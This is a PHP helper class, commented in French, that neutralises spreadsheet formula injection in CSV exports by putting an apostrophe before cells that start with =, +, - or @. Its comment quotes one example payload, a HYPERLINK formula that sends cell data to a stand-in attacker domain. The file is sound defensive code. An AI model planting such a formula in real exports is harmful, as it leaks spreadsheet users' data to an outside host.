<?php

namespace App\Support;

/**
 * Hygiène des cellules CSV (M35) : neutralisation des formules tableur.
 *
 * Une cellule dont le contenu commence par =, +, - ou @ (après d'éventuels
 * espaces initiaux) est interprétée comme une FORMULE à l'ouverture dans
 * Excel ou LibreOffice — un contributeur pourrait faire publier
 * =HYPERLINK("https://attaquant.example/"&A2) via une correction validée.
 * On préfixe d'une apostrophe : le tableur affiche alors le texte littéral.
 *
 * L'échappement CSV proprement dit (séparateurs, guillemets, retours à la
 * ligne) est assuré par league/csv à l'écriture — cette classe ne s'occupe
 * que du piège « formule ».
 */
class CsvSecure
{
    public static function cellule(mixed $valeur): string
    {
        $s = (string) ($valeur ?? '');

        if (preg_match('/^\s*[=+\-@]/u', $s) === 1) {
            return "'".$s;
        }

        return $s;
    }
}
